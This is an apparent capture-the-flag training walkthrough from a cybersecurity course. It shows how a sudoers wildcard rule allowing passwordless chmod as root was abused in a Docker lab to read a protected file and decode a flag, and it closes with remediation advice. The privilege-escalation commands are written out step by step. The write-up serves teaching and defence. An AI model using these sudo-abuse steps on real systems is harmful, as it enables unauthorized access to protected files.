# 🚩 Linux Privilege Escalation & Binary Flag Extraction (`Docker CTF Walkthrough`)

**Security Researcher:** Rawan Semrin  
**Program:** NCSC — Masar Cybersecurity Training (Linux Security & Privilege Escalation)  
**Target Environment:** Containerized Ubuntu `22.04.5 LTS` Challenge (`exercise_two:latest` via `SSH` on Port `2222`)  
**Vulnerability Exploited:** `CWE-732` / `MITRE ATT&CK T1548.003` (`Sudo` Wildcard `chmod` Misconfiguration)  
**Captured Flag:** `Ÿz-_4Bq`  
**Classification:** `TLP:WHITE` — Educational & Offensive Security Portfolio Case Study  

---

## 1. Challenge Summary & Attack Flow

This walkthrough documents the end-to-end solution of a containerized Linux privilege escalation challenge. After deploying the target Docker environment and authenticating as the low-privileged user `masar`, filesystem enumeration uncovered a restricted hidden file (`/usr/local/sbin/.secret_recipe.txt`). Auditing `sudo` privileges (`sudo -l`) revealed an overly permissive wildcard rule allowing passwordless `chmod` execution as `root` on any `.txt` path—enabling permission modification, secret extraction (`soya`), and binary flag decoding via `hexdump` and `Python 3`.

| Stage | Technique / Command | Key Finding / Artifact |
| :--- | :--- | :--- |
| **1. Environment Setup** | `sudo docker load --input exercise_two.tar` | Deployed `exercise_two:latest` and connected via `ssh masar@localhost -p 2222` |
| **2. Hidden File Discovery** | `find / -name "*.txt" 2>/dev/null` | Located restricted file `/usr/local/sbin/.secret_recipe.txt` (`Permission denied`) |
| **3. Sudo Enumeration** | `sudo -l` (`MITRE T1548.003`) | Identified `(root) NOPASSWD: /usr/bin/chmod [0-7][0-7][0-7] /*.txt` |
| **4. Privilege Abuse** | `sudo chmod 777 /usr/local/sbin/.secret_recipe.txt` | Granted world-read permissions and extracted secret ingredient: **`soya`** |
| **5. Binary Flag Extraction** | `validate soya` ➔ `hexdump -C` ➔ `Python 3` | Decoded raw binary stream to recover final flag: **`Ÿz-_4Bq`** |

---

## 2. Step-by-Step Technical Execution

### Step 1 & 2: Container Deployment & Hidden File Enumeration
Loaded the Docker image `exercise_two.tar`, started the container mapping port `2222 -> 22`, authenticated via SSH (`masar:masar123`), and enumerated all `.txt` files across the filesystem:

```bash
sudo systemctl start docker
sudo docker load --input exercise_two.tar
sudo docker run -d -p 2222:22 exercise_two:latest
ssh masar@localhost -p 2222
find / -name "*.txt" 2>/dev/null
```

<p align="center">
  <img src="images/01-docker-load-challenge-image.png" alt="Loading Docker Challenge Image exercise_two.tar" width="850" />
</p>
<p align="center">
  <img src="images/02-find-hidden-secret-file.png" alt="Discovering Hidden Secret File via find" width="850" />
</p>
---

### Step 3 & 4: Auditing `sudoers` & Exploiting Wildcard `chmod`
Attempting to read `/usr/local/sbin/.secret_recipe.txt` directly returned `Permission denied`. Running `sudo -l` revealed a misconfigured `sudoers` rule permitting `masar` to execute `/usr/bin/chmod` as `root` without a password on any path matching `/*.txt`. Changing the file mode to `777` exposed the secret ingredient (`soya`):

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/chmod [0-7][0-7][0-7] /*.txt
sudo chmod 777 /usr/local/sbin/.secret_recipe.txt
cat /usr/local/sbin/.secret_recipe.txt
```

<p align="center">
  <img src="images/03-sudo-l-chmod-misconfiguration.png" alt="Auditing sudo -l Wildcard chmod Misconfiguration" width="850" />
</p>
<p align="center">
  <img src="images/04-exploit-chmod-read-secret.png" alt="Exploiting sudo chmod to Read Secret Recipe" width="850" />
</p>

### Step 5 & 6: Binary Output Analysis & Python Flag Recovery
Executing `validate soya` produced raw non-printable binary bytes alongside the flag string. Redirected the output to `flag_output.bin`, copied it out of the Docker container (`docker cp`), inspected the byte offsets with `hexdump -C`, and extracted the exact flag bytes with `Python 3`:

```bash
validate soya > ~/flag_output.bin 2>&1
sudo docker cp 70c95eb3b8dc:/home/masar/flag_output.bin ~/Desktop/
hexdump -C ~/Desktop/flag_output.bin
python3 -c "
data = open('/home/rawan/Desktop/flag_output.bin','rb').read()
start = data.index(b': ') + 2
end = data.index(b'abnormal') - 1
print('FLAG:', data[start:end].decode('utf-8', errors='ignore'))
"
# Output -> FLAG: Ÿz-_4Bq
```

<p align="center">
  <img src="images/05-hexdump-binary-analysis.png" alt="Hexdump Byte Inspection of Flag Binary Output" width="850" />
</p>
<p align="center">
  <img src="images/06-python-flag-extraction.png" alt="Python 3 Binary Parsing and Flag Recovery" width="850" />
</p>

---

## 3. Security Lessons & Remediation

1. **Avoid Wildcards (`*`) in `/etc/sudoers`:** Wildcard path matching (`/*.txt`) allows globbing across subdirectories (`/` matches `/usr/local/sbin/.secret_recipe.txt`). Always specify exact, immutable file paths in `sudoers` rules.
2. **Restrict `chmod` / `chown` Delegation:** Never grant `NOPASSWD` `sudo` access to permission-modifying utilities (`chmod`, `chown`, `setfacl`), as they can be abused to alter permissions on sensitive system files (`/etc/shadow`, `/etc/sudoers`).
